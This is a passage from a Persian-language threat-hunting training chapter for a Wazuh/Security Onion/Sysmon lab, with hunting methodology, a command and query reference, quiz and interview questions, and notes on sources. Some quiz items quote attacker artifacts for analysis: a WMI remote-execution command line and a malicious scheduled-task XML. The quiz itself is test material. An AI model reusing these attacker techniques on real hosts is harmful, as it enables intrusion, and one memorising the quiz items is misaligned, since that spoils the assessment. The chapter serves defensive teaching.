  تمرین کنترل‌شده‌ی همکار بودند و ground truth آن را تأیید کرد. هیچ رفتار دیگری از گزارش پیدا نشد.
اطمینان : بالا برای اجرای راه دور، حساب‌های تازه، discovery و تونل SSH.
  متوسط برای DLL side-loading و ابزارهای RMM بدون service، چون داده‌ی لازم را کامل نداریم.
کار انجام‌شده : 9 detection تازه، آزمون‌شده. 2 gap داده (Sysmon image load، RMM portable) با ticket.
پیشنهاد : گروه firewall «WMI» و «Remote Scheduled Tasks» روی workstation‌ها بسته بماند. ایجاد حساب در
  Domain Admins فقط با change ticket. hunt بعدی : exfiltration با حجم بالا روی SSH و SFTP.
```

- خلاصه‌ی مدیریتی جمله‌ی «ما سالمیم» ندارد. می‌گوید چه چیزی را با چه اطمینانی بررسی کردیم.
- ‏gap‌ها در خلاصه‌اند، نه فقط در گزارش فنی. مدیر باید بداند کجا را نمی‌بینیم.

### 4.4 تأیید

- ‏ground truth : روی WS01، WS02 و DC01 : `.\L3-01-Invoke-ScenarioSeed.ps1 -Part Reveal`. فهرست کارها با زمان دقیق. با جدول‌های گام 5 مقایسه کن. هر اختلاف یا یعنی hunt چیزی را ندید، یا ساعت‌ها با هم نمی‌خوانند.
- ‏detection‌ها : جدول گام 6.
- ‏hunt record‌ها : پنج فایل H-2027-004 تا H-2027-008 با قالب `L3-01-hunt-record-template.md`.
- پاک‌سازی : `-Part Remove` روی هر سه host. حساب `svc_veeam.bkp` و هر حساب آزمون دیگر حذف، گروه‌های firewall ‏WS02 بسته، و فایل‌های `C:\Windows\Temp\*.tmp` ساخته‌شده پاک می‌شوند. Remove فقط چیزهایی را پاک می‌کند که در `C:\ProgramData\L301Seed\scenario.json` ثبت کرده. روی WS02 نام فایل‌های خروجی در state همان host نیست (Operator روی WS01 ثبتشان کرده)، پس Remove فقط فایل‌هایی با شکل دقیق seed را پاک می‌کند که بعد از Part ‏Target ساخته شده‌اند، و قبل از پاک کردن فهرستشان را ثبت می‌کند.

### 4.5 خلاصه‌ی روش

1. گزارش را برای رفتار بخوان، نه برای IOC.
2. هر رفتار : ATT&CK، داده‌ی لازم، وضعیت داده.
3. فرضیه فقط برای رفتاری که داده‌اش هست. بقیه gap.
4. هر hunt منفی با یک آزمون پوشش.
5. هر hunt مثبت یا یک detection تازه، یا تأیید یک detection موجود.
6. خلاصه با سطح اطمینان و gap، نه با «سالمیم».

## 5. اشتباه‌های رایج و نکته‌های میدانی

- ‏hunt بدون فرضیه : «یک نگاهی بینداز» هیچ‌وقت تمام نمی‌شود و نتیجه‌اش قابل دفاع نیست. حتی baseline hunt یک سؤال و یک منبع داده‌ی مشخص دارد.
- ‏stacking روی alerts : در Wazuh، `wazuh-alerts-*` فقط event‌های با level 3 به بالاست. فرزندهای level 0 ‏(مثل 61619) رایج‌ترین رفتارها را حذف می‌کنند و دم را جعل می‌کنند. برای hunt روی event خام، archives.
- ‏volume به‌جای prevalence : ‏task کاشته‌شده 474 بار اجرا شد. مرتب‌سازی بر اساس تعداد آن را در سر جدول قایم می‌کند.
- ‏population ناهمگن : ‏DC01 کنار workstation‌ها همه چیز را «نادر» می‌کند. peer group بساز.
- ‏normalization ناقص یا افراطی : بدون normalize، OneDrive هر کاربر یکتا می‌شود. با normalize افراطی، فایل مهاجم با فایل مشروع یکی می‌شود. regex‌ها را تست و ثبت کن.
- ‏terms صعودی در OpenSearch : برای مقدارهای نادر دقیق نیست. composite با صفحه‌بندی.
- اعتماد به `Author` و `RegDate` : هر دو در XML ‏task هستند و هر کسی که task را می‌سازد آن‌ها را تعیین می‌کند. با 4698 و زمان فایل مقایسه کن.
- ‏inventory فقط از API : task با `SD` حذف‌شده در `Get-ScheduledTask` نیست. سه منبع : API، فایل، registry.
- ‏inventory بدون elevation : task‌های SYSTEM و کلیدهای TaskCache ناقص خوانده می‌شوند، بی‌آن‌که خطا بدهد.
- ‏hunter که پاک می‌کند : پاک کردن task در وسط hunt، evidence را از بین می‌برد و ممکن است مهاجم را خبر کند. تحویل به IR.
- امتیاز مدل به‌جای verdict : NTP امتیاز کامل می‌گیرد. امتیاز ترتیب بررسی است.
- فراموش کردن سوراخ داده : یک خاموشی 12 دقیقه‌ای در beacon یک «gap» می‌سازد که اگر دفتر lab را نخوانی، تعبیرش می‌کنی.
- ‏hunt منفی بدون آزمون پوشش : «چیزی پیدا نشد» بدون اثبات این‌که query رفتار را می‌دید، بی‌ارزش است.
- ‏hunt بی‌سقف : ‏time box بگذار. اگر تمام شد، همان را ثبت کن.
- فعالیت خود hunter : اجرای inventory، Dev Tools و WinRM خودشان event می‌سازند. زمانشان را ثبت کن تا hunter بعدی آن‌ها را با مهاجم اشتباه نگیرد.
- ‏IOC sweep به اسم hunt : مفید است، ولی hunt نیست. در گزارش جدا بنویس.
- هر hunt یک rule ‏real-time : ‏103110 هر 15 دقیقه یک alert می‌سازد. بعضی الگوها analytic زمان‌بندی‌شده یا dashboard هستند، نه rule.
- ‏archives روشن ماندن : حجم و داده‌ی شخصی. retention صریح بگذار (ISM) و در قرارداد بنویس.
- ‏hunt با حساب admin ‏indexer : یک `DELETE` اشتباه در Dev Tools. نقش فقط‌خواندنی بساز (بخش 10.2).
- ساعت رابط کاربری : SOC و Wazuh dashboard ممکن است زمان را به وقت مرورگر نشان دهند. قبل از مقایسه‌ی دو کنسول، تنظیم time zone هر دو را چک کن.
- ‏Pyramid of Pain وارونه : ساختن hunt روی نام فایل یا نام task ‏(`edgehealth.cmd`) یعنی IOC. hunt را روی رفتار بساز : script در ProgramData، تکرار کوتاه، نویسنده‌ی انسانی.

## 6. بینش‌های senior در برابر junior

### 6.1 «همه‌ی Sysmon‌ها در alerts هست»

موقعیت : در lab، rule دیداری 100100 هر Sysmon 1 را level 3 می‌کند. analyst جفت parent و child را روی `wazuh-alerts-*` ‏stack می‌کند.
‏junior : فرض می‌کند alerts کامل است. می‌بیند `services.exe → svchost.exe` نادر است و نیم روز روی آن وقت می‌گذارد.
‏senior : اول می‌پرسد «این index چه چیزی را **ندارد**؟». می‌داند فرزندهای level 0 یک parent، مثل 61619، event را قبل از 100100 می‌گیرند. hunt را روی archives می‌برد یا ناقص بودن را در hunt record می‌نویسد.
درس : قبل از شمردن، بدان چه چیزی شمرده نمی‌شود.

### 6.2 نادر یعنی کم host، نه کم event

موقعیت : یک task روی یک workstation هر 15 دقیقه اجرا می‌شود.
‏junior : جفت‌ها را بر اساس تعداد event صعودی مرتب می‌کند. این جفت با 474 event در میانه‌ی جدول است و دیده نمی‌شود.
‏senior : برای persistence و ابزار، prevalence (تعداد host) را می‌شمرد. volume را برای beacon و brute force نگه می‌دارد. هر دو عدد را کنار هم چاپ می‌کند.
درس : عدد درست را بشمار؛ همه‌ی عددها یک سؤال را جواب نمی‌دهند.

### 6.3 beacon ‏کامل معمولاً ماشین است

موقعیت : مدل beacon چهار جفت با امتیاز 0.99 و یک جفت با 0.96 برمی‌گرداند.
‏junior : از بالا شروع می‌کند و NTP را به‌عنوان C2 ‏escalate می‌کند، یا بعد از چهار FP از ادامه دلسرد می‌شود.
‏senior : ستون prevalence مقصد را نگاه می‌کند. مقصدی که همه‌ی سرورهای لینوکس هر 1024 ثانیه با 48 بایت صدا می‌زنند، chrony است. allowlist مستند می‌گذارد و جفت تک‌host را اول بررسی می‌کند.
درس : امتیاز ترتیب را می‌دهد، context ‏verdict را.

### 6.4 task ای که API نشانش نمی‌دهد

موقعیت : analyst با `Get-ScheduledTask` روی همه‌ی host‌ها inventory می‌گیرد و stack می‌کند. هیچ چیز نادری نیست.
‏junior : گزارش می‌کند «persistence با scheduled task پیدا نشد».
‏senior : می‌داند Tarrask با حذف مقدار `SD` در `TaskCache\Tree` ‏task را از API و `schtasks` پنهان می‌کرد، در حالی که task اجرا می‌شد. inventory را از سه منبع می‌گیرد و هر ناهمخوانی را یک یافته می‌داند. elevation را هم چک می‌کند، چون بدون آن registry ناقص خوانده می‌شود.
درس : ابزاری که مهاجم می‌تواند فریبش دهد، تنها منبع inventory نباشد.

### 6.5 «پیدا نشد» یعنی چه؟

موقعیت : ‏hunt تونل SSH ‏(H-2027-008) هیچ نتیجه‌ای نمی‌دهد. مدیر می‌پرسد «پس سالمیم؟»
‏junior : «بله، هیچ چیزی نبود.»
‏senior : «در این داده، در این بازه، با این روش، شاهدی نبود. ثابت کردم query اجرای `ssh.exe` را می‌بیند. RMM بدون service را نمی‌بینیم؛ آن یک gap است.» آزمون پوشش را اجرا کرده و سطح اطمینان را جدا برای هر بخش فرضیه می‌گوید.
درس : نتیجه‌ی منفی بدون آزمون پوشش و سطح اطمینان، یک ادعاست، نه یافته.

### 6.6 ‏hunter پاک نمی‌کند

موقعیت : در وسط hunt، task مخرب روی WS02 پیدا می‌شود.
‏junior : task را پاک می‌کند و فایل را حذف می‌کند تا «تهدید را برطرف کند».
‏senior : هیچ چیز را تغییر نمی‌دهد. hash و زمان‌ها را ثبت می‌کند، یک یادداشت تحویل با «چه چیزی دست‌نخورده است» می‌نویسد و پرونده را به IR می‌دهد. می‌داند ممکن است همان مهاجم روی host‌های دیگر هم باشد، و containment زودهنگام روی یک host بقیه را خبر می‌کند (تصمیم containment در برابر observe، L2-01).
درس : ‏hunt پیدا می‌کند و تحویل می‌دهد؛ containment تصمیم IR است.

### 6.7 هر الگو rule نیست

موقعیت : ‏hunt ‏beacon و hunt ‏parent و child هر دو الگوی تکرارپذیر دادند.
‏junior : برای هر دو rule ‏real-time می‌نویسد. rule ‏curl هر 15 دقیقه یک alert می‌سازد و rule ‏«جفت نادر» بی‌معنی است، چون نادر بودن روی یک event قابل تشخیص نیست.
‏senior : جدا می‌کند : چیزی که روی یک event دقیق است، rule می‌شود (103111). چیزی که به آمار چند روزه نیاز دارد، analytic زمان‌بندی‌شده می‌شود (103112 و 103120). حجم هر rule را روی 7 روز گذشته می‌سنجد و FP‌ها را قبل از production می‌داند.
درس : شکل detection از شکل شاهد می‌آید.

## 7. خلاصه‌ی دستورها و query‌ها

| دستور یا query | ابزار | هدف | مثال آماده |
|---|---|---|---|
| ‏`logall_json` | ‏Wazuh manager، root | ‏archives را روشن کن | `sed -i 's\|<logall_json>no</logall_json>\|<logall_json>yes</logall_json>\|' /var/ossec/etc/ossec.conf && systemctl restart wazuh-manager` |
| ‏`archives: enabled: true` | ‏Filebeat روی wazuh | ‏index کردن archives | ویرایش `/etc/filebeat/filebeat.yml`، بعد `systemctl restart filebeat` |
| ‏`_cat/indices` | ‏curl روی wazuh | ‏index‌های archives ساخته شد؟ | `curl -sk -u admin "https://127.0.0.1:9200/_cat/indices/wazuh-archives-*?v"` |
| ‏ISM policy | ‏curl روی wazuh | پاک کردن archives بعد از 21 روز | `curl -sk -u admin -X PUT https://127.0.0.1:9200/_plugins/_ism/policies/l301-archives-lab -H 'Content-Type: application/json' -d @L3-01-ism-archives-lab.json` |
| ‏data readiness | ‏Dev Tools | تعداد event هر host و channel در پنجره | ‏`GET wazuh-archives-4.x-*/_search` با terms روی `agent.name` و `data.win.system.channel` (بخش 3.2.2) |
| ‏histogram ساعتی | ‏Dev Tools | سوراخ داده | ‏`date_histogram` روی `timestamp` با `fixed_interval: 1h` (بخش 3.2.2) |
| ‏4698 در پنجره | ‏Discover، archives | ‏task‌های ساخته‌شده | `data.win.system.eventID:4698 and data.win.system.channel:"Security"` |
| ‏TaskScheduler 200 | ‏Dev Tools | ‏frequency اجرای task | ‏terms روی `data.win.eventdata.taskName` با فیلتر channel و eventID 200 (بخش 3.3) |
| ‏inventory ‏task | ‏PowerShell ‏elevated روی هر host | وضعیت زنده از سه منبع | `.\L3-01-Get-TaskInventory.ps1 -OutCsv C:\Hunt\H-2027-001\tasks-WS02.csv` |
| ‏stack ‏task | ‏SRV-LNX01 | ‏long tail در peer group | `python3 L3-01-hunt-stack.py tasks --csv tasks-*.csv --peer-group workstations=WS01,WS02 --since 2026-12-05 --max-prevalence 1` |
| ‏pivot به logon | ‏Discover، archives | ‏session سازنده | `agent.name:WS02 and data.win.system.eventID:4624 and data.win.eventdata.targetLogonId:"0x3e1f2a7"` |
| ‏Sysmon 1 ‏workstation | ‏Discover، archives | دیدن process creation | `data.win.system.providerName:"Microsoft-Windows-Sysmon" and data.win.system.eventID:1 and agent.name:(WS01 or WS02)` |
| ‏composite جفت‌ها | ‏Dev Tools | همه‌ی جفت‌ها با prevalence | ‏`composite` روی parentImage و image با `cardinality` روی `agent.name` (بخش 3.4) |
| ‏stack جفت‌ها | ‏SRV-LNX01 | ‏long tail جفت‌ها، normalize شده | `python3 L3-01-hunt-stack.py pairs --index 'wazuh-archives-4.x-*' --from 2027-03-08T08:00:00Z --to 2027-03-15T08:00:00Z --peer-group workstations=WS01,WS02 --with-parent-cmd --max-prevalence 1 --insecure` |
| فرزندان یک parent | ‏SRV-LNX01 | ‏conditional rarity | `python3 L3-01-hunt-stack.py pairs ... --children-of 'c:\windows\system32\cmd.exe'` |
| جفت‌های تازه | ‏cron روی SRV-LNX01 | ‏analytic شبانه | `python3 L3-01-hunt-stack.py pairs --index 'wazuh-archives-4.x-*' --relative-days 7 --baseline-days 7 --new-only --with-parent-cmd --insecure --jsonl-out /var/log/l301/new-pairs.jsonl` |
| ‏binary جابه‌جاشده | ‏SRV-LNX01 | ‏OriginalFileName سیستمی بیرون از System32 | `python3 L3-01-hunt-stack.py relocated --index 'wazuh-archives-4.x-*' --from 2027-03-15T08:00:00Z --to 2027-03-22T08:00:00Z --insecure` |
| ‏egress | ‏SO، Hunt | مقصدهای بیرون از LAN | `event.dataset:conn AND source.ip:"10.10.10.0/24" AND NOT destination.ip:"10.10.10.0/24" \| groupby source.ip destination.ip destination.port` |
| ‏SNI | ‏SO، Hunt | نام سرور TLS | `event.dataset:ssl AND destination.ip:"10.10.99.5" \| groupby source.ip ssl.server_name` |
| ‏DNS | ‏SO، Hunt | چه کسی نام را پرسید | `event.dataset:dns AND dns.query.name:*l301lab.test \| groupby source.ip dns.query.name` |
| ‏Zeek خام | ‏so01 و ANL01 | انتقال با hash | `sudo tar -C /nsm/zeek/logs -czf /tmp/so01-zeek-H2027003.tgz 2027-03-08 ... 2027-03-15 && sha256sum /tmp/so01-zeek-H2027003.tgz` |
| امتیاز beacon | ‏ANL01 | ‏M-ATH | `python3 L3-01-beacon-hunt.py --zeek /cases/hunt/H-2027-003/zeek --from 2027-03-08T08:00:00Z --to 2027-03-15T08:00:00Z --scope egress --internal 10.10.10.0/24` |
| ‏allowlist ‏beacon | ‏ANL01 | حذف FP مستند | `python3 L3-01-beacon-hunt.py ... --scope all --allow 'udp/123->10.10.10.10'` |
| ‏Sysmon 22 | ‏Discover، archives | انتساب DNS به process | `agent.name:WS02 and data.win.system.eventID:22 and data.win.eventdata.queryName:"cdn-sync.l301lab.test"` |
| ‏discovery burst | ‏Dev Tools | تنوع ابزار discovery در 10 دقیقه | ‏terms روی user، `date_histogram` ‏10m، `cardinality` روی originalFileName (بخش 4.3) |
| اجرای راه دور | ‏Discover، archives | ‏WMI و services و mmc به shell | `data.win.system.eventID:1 and data.win.eventdata.parentImage:(*\\WmiPrvSE.exe or *\\services.exe or *\\mmc.exe) and data.win.eventdata.image:(*\\cmd.exe or *\\powershell.exe)` |
| ‏task کوتاه‌عمر | ‏Discover، archives | ساخت و حذف task | `data.win.system.eventID:(4698 or 4699)` |
| حساب Tier 0 | ‏Discover، archives | حساب تازه و عضویت | `agent.name:DC01 and data.win.system.eventID:(4720 or 4728 or 4732 or 4756)` |
| ‏SSH از Windows | ‏Discover، archives | تونل | `data.win.system.eventID:1 and data.win.eventdata.originalFileName:"ssh.exe"` |
| ‏rule‌های این فصل | ‏Threat Hunting | ‏alert‌های hunt | `rule.groups:l301_hunt and rule.id:[103130 TO 103138]` |
| ‏seed | ‏PowerShell روی host | کاشتن، دیدن، پاک کردن | ‏`.\L3-01-Invoke-HuntSeed.ps1 -Action Plant` و `-Action Reveal` و `-Action Remove` |
| ‏seed سناریو | ‏PowerShell روی host | داده‌ی بخش 4 | `.\L3-01-Invoke-ScenarioSeed.ps1 -Part Operator -Target WS02` |

## 8. سؤال‌های آزمون

پاسخ‌نامه در انتهای فصل است. اول خودت حل کن.

**سؤال 1 (چندگزینه‌ای).** کدام یک threat hunt است؟
الف) بررسی alert ‏103101 روی WS02
ب) جست‌وجوی hash‌های یک گزارش تازه در archives
ج) آزمون این فرضیه که روی workstation‌ها task ای با prevalence 1 و action در ProgramData هست، بدون هیچ alert
د) ساخت dashboard برای تعداد alert‌های روزانه

**سؤال 2 (چندگزینه‌ای).** کدام یک از سه نوع hunt در PEAK نیست؟
الف) hypothesis-driven ب) baseline ج) IOC-driven د) model-assisted

**سؤال 3 (پاسخ کوتاه).** چهار جزء ABLE را نام ببر و برای hunt beacon این فصل هر کدام را در یک خط بنویس.

**سؤال 4 (پاسخ کوتاه، مصاحبه‌ای).** «یک task روی یک host در 5 روز 474 بار اجرا شده. در stack ‏parent و child بر اساس تعداد event، وسط جدول است. چرا junior آن را ندید و تو چه عددی را می‌شمردی؟»

**سؤال 5 (پاسخ کوتاه، مصاحبه‌ای).** «در lab ما Sysmon 1 با rule دیداری level 3 دارد. همکارم روی `wazuh-alerts-*` جفت‌ها را stack کرده. نتیجه قابل اعتماد است؟» با یک مثال مشخص از ruleset جواب بده.

**سؤال 6 (query بنویس).** در Discover روی `wazuh-archives-*`، یک DQL بنویس که همه‌ی 4698‌های WS02 را برگرداند که سازنده‌شان حساب کامپیوتر (با `$` در انتها) نیست.

**سؤال 7 (query بنویس).** یک query ‏OQL در Hunt ‏Security Onion بنویس که همه‌ی اتصال‌های Zeek از 10.10.10.0/24 به مقصدهای بیرون از آن را با گروه‌بندی بر اساس مبدأ، مقصد و پورت مقصد نشان دهد.

**سؤال 8 (query بنویس).** یک درخواست Dev Tools بنویس که برای WS01 و WS02 همه‌ی جفت‌های `parentImage` و `image` در Sysmon 1 را با تعداد host‌های هر جفت برگرداند. چرا composite و نه terms؟

**سؤال 9 (log بخوان).** این تکه از `TaskContent` یک 4698 است. سه ویژگی مشکوک را نام ببر و برای هر کدام بگو چرا.

```xml
<RegistrationInfo><Date>2027-04-02T22:41:09</Date><Author>CORP\s.rahimi</Author><URI>\GoogleUpdateTaskUserCore</URI></RegistrationInfo>
<Triggers><LogonTrigger><Enabled>true</Enabled></LogonTrigger><TimeTrigger><Repetition><Interval>PT5M</Interval></Repetition><StartBoundary>2027-04-02T22:45:00</StartBoundary></TimeTrigger></Triggers>
<Actions Context="Author"><Exec><Command>C:\Users\Public\Libraries\gup.vbs</Command></Exec></Actions>
```

**سؤال 10 (خروجی بخوان، مصاحبه‌ای).** خروجی مدل beacon این است. کدام را اول بررسی می‌کنی و چرا؟ کدام احتمالاً FP است؟

```text
score  src           dst          port proto conns  med_int  mad/med  size_share  dst_prev
0.99   10.10.10.30   10.10.10.10  123  udp   590    1024s    0.000    1.00        4
0.94   10.10.10.21   10.10.99.5   8443 tcp   1210   300s     0.110    0.92        1
0.88   10.10.10.10   10.10.10.50  1514 tcp   12     ...      ...      ...         3
```

**سؤال 11 (چندگزینه‌ای).** چرا terms aggregation با ترتیب صعودی برای long tail مناسب نیست؟
الف) OpenSearch ترتیب صعودی را پشتیبانی نمی‌کند
ب) هر shard فقط مقدارهای برتر خودش را برمی‌گرداند و مقدار نادر ممکن است در نتیجه نیاید یا تعدادش غلط باشد
ج) terms روی field‌های keyword کار نمی‌کند
د) terms حداکثر 10 مقدار برمی‌گرداند

**سؤال 12 (پاسخ کوتاه).** ترفند Tarrask چه بود، و inventory این فصل چطور آن را می‌گیرد؟

**سؤال 13 (پاسخ کوتاه).** چهار چیزی را که قبل از stacking مسیرها و نام task‌ها normalize می‌کنی بنویس، و یک خطر normalization افراطی.

**سؤال 14 (چندگزینه‌ای).** «مسمومیت baseline» یعنی :
الف) داده‌ی baseline با log جعلی پر شده
ب) مهاجم قبل از ساخت baseline در محیط بوده و رفتارش «عادی» ثبت شده
ج) baseline بیش از حد قدیمی است
د) baseline روی peer group اشتباه ساخته شده

**سؤال 15 (rule بنویس).** یک rule ‏Wazuh بنویس : Sysmon 1 که `originalFileName` آن `curl.exe` است و command line آن `-k` یا `--insecure` دارد. level 8، parent‌های 61603 و 61618، ATT&CK ‏T1105.

**سؤال 16 (پاسخ کوتاه).** چرا برای فاصله‌های beacon از MAD استفاده می‌کنی، نه انحراف معیار؟ با مثال reboot جواب بده.

**سؤال 17 (مصاحبه‌ای).** «یک hunt دو روزه برای تونل SSH انجام دادی و چیزی پیدا نکردی. مدیر می‌پرسد : پس سالمیم؟» جواب تو چیست؟

**سؤال 18 (مصاحبه‌ای).** «وسط hunt یک scheduled task مخرب روی یک workstation پیدا کردی. با آن چه می‌کنی؟»

**سؤال 19 (سناریو).** ساعت 02:10 UTC، حساب `CORP\helpdesk.03` روی WS01 در 6 دقیقه `whoami /groups`، `nltest /domain_trusts`، `net group "domain admins" /dom` و `quser /server:DC01` را اجرا می‌کند. 02:19 روی WS02 یک Sysmon 1 هست : parent ‏`WmiPrvSE.exe`، command line ‏`cmd.exe /Q /c ipconfig 1> \\127.0.0.1\ADMIN$\__1805762340.11 2>&1`. گام‌های بعدی، verdict محتمل، و این‌که این دیگر hunt است یا نه را توضیح بده.

**سؤال 20 (سناریو).** یک مشتری تازه گزارش نفوذ یک گروه ransomware را فرستاده و می‌گوید sweep ‏IOC صفر بود. دو روز وقت داری. برنامه‌ی کار، خروجی‌ها و این‌که به مشتری دقیقاً چه چیزی تحویل می‌دهی را بنویس.

## 9. سؤال‌های مصاحبه

پاسخ‌ها در پاسخ‌نامه‌ی مصاحبه، بعد از پاسخ‌نامه‌ی آزمون.

1. ‏[L1] ‏threat hunting چیست و با triage ‏alert چه فرقی دارد؟
2. ‏[L1] یک فرضیه‌ی خوب hunt چه ویژگی‌هایی دارد؟ یک مثال بزن.
3. ‏[L2] یک hunt را که در lab خودت انجام دادی، از اول تا آخر برایم تعریف کن.
4. ‏[L2] ‏stacking را توضیح بده. کجا شکست می‌خورد؟
5. ‏[L2] روی یک host یک scheduled task با نام شبیه Microsoft پیدا کردی که روی بقیه نیست. اول چه چیزی را چک می‌کنی؟
6. ‏[L2] ‏hunt تو هیچ نتیجه‌ای نداد. این خبر خوبی است؟
7. ‏[L2] چطور رفتارهای یک گزارش threat intel را بدون IOC‌هایش hunt می‌کنی؟
8. ‏[L3] در یک مشتری تازه، اولین hunt را چطور انتخاب می‌کنی؟
9. ‏[L3] برای پیدا کردن beacon در شبکه‌ای با 5,000 host و یک proxy، یک روش طراحی کن.
10. ‏[L3] ارزش یک برنامه‌ی hunting را چطور اندازه می‌گیری؟
11. ‏[L3] کی یک hunt را به detection تبدیل می‌کنی و کی نه؟
12. ‏[L3] ‏SIEM مشتری فقط alert نگه می‌دارد، نه event خام. چطور hunt می‌کنی و چه trade-off‌هایی داری؟
13. ‏[L3] وسط hunt یک C2 فعال پیدا کردی. دقیقاً چه کار می‌کنی؟
14. ‏[L2] در hunting، false positive و benign true positive چه فرقی دارند؟ از کار خودت مثال بزن.

## 10. افزوده‌ها

### 10.1 نسخه‌ها در برابر release رسمی فعلی

این فصل «baseline check» نمی‌خواست، ولی چون نسخه‌ها را جست‌وجو کردم، تفاوت‌ها را می‌نویسم. baseline ‏lab تغییر نکرده.

| جزء | ‏baseline ‏lab | وضعیت رسمی در 13 دسامبر 2026 | اثر روی این فصل |
|---|---|---|---|
| ‏Wazuh | 4.14.11 | ‏4.14.11، منتشرشده 25 نوامبر 2026، آخرین نسخه‌ی شاخه‌ی 4.14 | هیچ |
| ‏Security Onion | 2.4.211 | ‏2.4 از 1 اکتبر 2026 ‏EOL است. نسخه‌ی فعلی 3.4.0 (2 نوامبر 2026) | ‏OQL ‏`groupby` در 2.4 مستند است. اگر به 3.x رفتی، syntax را با مستندات 3 چک کن |
| ‏Sysmon | ‏15.21، schema 4.91 | یک منبع ثانویه 15.22 را آخرین نسخه گزارش کرده (10 سپتامبر 2026). از صفحه‌ی Microsoft تأیید نکردم | هیچ field ای در این فصل به 15.22 وابسته نیست |
| ‏ATT&CK | v20.1 | ‏v20.0 در 13 اکتبر 2026 و v20.1 در 5 نوامبر 2026 (changelog سایت ATT&CK) | ‏ID‌ها با v20.1. صفحه‌ی Version History سایت هنوز v19 را نشان می‌داد؛ ناهمخوانی خود سایت است |

### 10.2 افزوده‌های این فصل

هر کدام اجرا شده و در فایل‌ها یا متن هست.

- ‏**افزوده** : نقش فقط‌خواندنی برای hunt روی indexer. بخش 3.4 از کاربر `hunt_ro` استفاده می‌کند. ساخت، روی wazuh با root :

```bash
curl -sk -u admin -X PUT 'https://127.0.0.1:9200/_plugins/_security/api/roles/hunt_ro' -H 'Content-Type: application/json' \
  -d '{"cluster_permissions":["cluster_composite_ops_ro"],"index_permissions":[{"index_patterns":["wazuh-alerts-*","wazuh-archives-*"],"allowed_actions":["read"]}]}'
umask 077; read -rs P; printf '{"password":"%s"}' "$P" > /root/hunt_ro.json; unset P
curl -sk -u admin -X PUT 'https://127.0.0.1:9200/_plugins/_security/api/internalusers/hunt_ro' -H 'Content-Type: application/json' -d @/root/hunt_ro.json
shred -u /root/hunt_ro.json
curl -sk -u admin -X PUT 'https://127.0.0.1:9200/_plugins/_security/api/rolesmapping/hunt_ro' -H 'Content-Type: application/json' -d '{"users":["hunt_ro"]}'
curl -sk -u hunt_ro 'https://127.0.0.1:9200/wazuh-archives-*/_count'
```

‏`_count` باید کار کند و `curl -sk -u hunt_ro -X DELETE .../wazuh-archives-4.x-2027.03.08` باید 403 بدهد. password را از vault ‏`SOC-LAB` بیاور. این کاربر برای ورود به dashboard کافی نیست؛ فقط برای API است. این‌که ابزار تغییر password ‏Wazuh یا اجرای دوباره‌ی securityadmin کاربران ساخته‌شده با API را دست‌نخورده می‌گذارد را تأیید نکرده‌ام (بخش 10.4).

- ‏**افزوده** : `L3-01-ism-archives-lab.json`، retention ‏21 روزه برای archives با `ism_template` خودکار. مکمل policy ‏500 نفره‌ی L3-08.
- ‏**افزوده** : حالت `-Blind` در `L3-01-Invoke-HuntSeed.ps1` برای تمرین بدون دانستن جواب، با ground truth قفل‌شده.
- ‏**افزوده** : inventory سه‌منبعی task‌ها (API، فایل XML، registry) و ستون `SdPresent` برای الگوی Tarrask. بدون این، hunt ‏1 در برابر task پنهان کور بود.
- ‏**افزوده** : `--with-parent-cmd` در `L3-01-hunt-stack.py` که نام سرویس svchost را به کلید stack اضافه می‌کند. همین dimension ‏task کاشته‌شده را از task‌های عادی جدا کرد.
- ‏**افزوده** : حالت `relocated` در همان اسکریپت که فهرست binary‌های سیستمی را از داده‌ی خود محیط یاد می‌گیرد (H-2027-004).
- ‏**افزوده** : دو analytic شبانه، جفت‌های تازه (103112) و beacon ‏(103120)، با خروجی JSON و rule ‏Wazuh. این همان پله‌ی HMM4 است.
- ‏**افزوده** : `L3-01-hunt-backlog.csv`، صف ایده‌های hunt با ستون‌های ABLE، منبع، داده، وضعیت داده و امتیاز اولویت. امتیاز = اثر (1 تا 3) × احتمال (1 تا 3) × آمادگی داده (0 تا 2)؛ ایده‌ای که داده ندارد امتیاز صفر می‌گیرد و اول یک ticket داده می‌خواهد. ایده‌های «hunt بعدی» همه‌ی hunt‌های این فصل در آن هستند.
- ‏**افزوده** : `L3-01-hunt-record-template.md`، قالب hunt record بر پایه‌ی PEAK، با بخش «فعالیت خود hunter» و «آزمون پوشش».
- ‏**افزوده** : allowlist ‏beacon با دلیل و تاریخ انقضا (`--allow` و `--allow-file` در `L3-01-beacon-hunt.py`). allowlist بی‌تاریخ، یک کور شدن دائمی است.
- ‏**افزوده** : دفتر فعالیت hunter. هر hunt record زمان اجرای inventory، Dev Tools و WinRM را دارد تا hunt بعدی آن‌ها را با مهاجم اشتباه نگیرد. در دوره‌های طولانی، یک CDB list از زمان‌های hunt بساز و در Threat Hunting با آن فیلتر کن.
- ‏**افزوده** : پیوند به L3-03. هر hunt منفی این فصل یک ردیف «آزمون با Atomic Red Team» در backlog دارد، تا وقتی Atomic در L3-03 آمد، پوشش واقعاً ثابت شود.

### 10.3 منابع چک‌شده

| منبع | چه چیزی را تأیید کرد |
|---|---|
| ‏Splunk، «Introducing the PEAK Threat Hunting Framework» و «Hypothesis-Driven Hunting with the PEAK Framework» | معنی PEAK ‏(Prepare، Execute، Act with Knowledge)، سه نوع hunt ‏(hypothesis-driven، baseline، M-ATH)، Knowledge در هر مرحله، ABLE برای فرضیه، مستقل از vendor بودن |
| ‏Splunk، PDF «PEAK Threat Hunting Framework» (از نتیجه‌ی جست‌وجو) | این‌که هر سه نوع hunt همان سه مرحله را دارند |
| ‏The DFIR Report، «From Bing Search to Ransomware: Bumblebee and AdaptixC2 Deliver Akira»، 29 ژوئن 2026 | رفتارهای جدول بخش 4.3. حدود نیمه‌ی اول صفحه کامل خوانده شد؛ نیمه‌ی دوم فقط به شکل خلاصه |
| ‏Check Point Research، «DFIR Report: The Gentlemen» (2026) | به‌عنوان گزینه‌ی دوم سناریو بررسی شد؛ ATT&CK آن را در T1053.005 مرجع داده. در فصل استفاده نشد |
| ‏attack.mitre.org، صفحه‌ی Updates October 2026 و changelog سایت | ‏v20 در 13 اکتبر 2026 و v20.1 در 5 نوامبر 2026 |
| ‏Elastic docs، «Remap detection rules to MITRE ATT&CK v19» | تقسیم Defense Evasion به Stealth ‏(TA0005) و Defense Impairment ‏(TA0112) و ادغام T1562 در T1685. منبع vendor است، نه MITRE |
| ‏documentation.wazuh.com، release notes 4.14.11 | ‏4.14.11 در 25 نوامبر 2026 آخرین نسخه‌ی 4.14 |
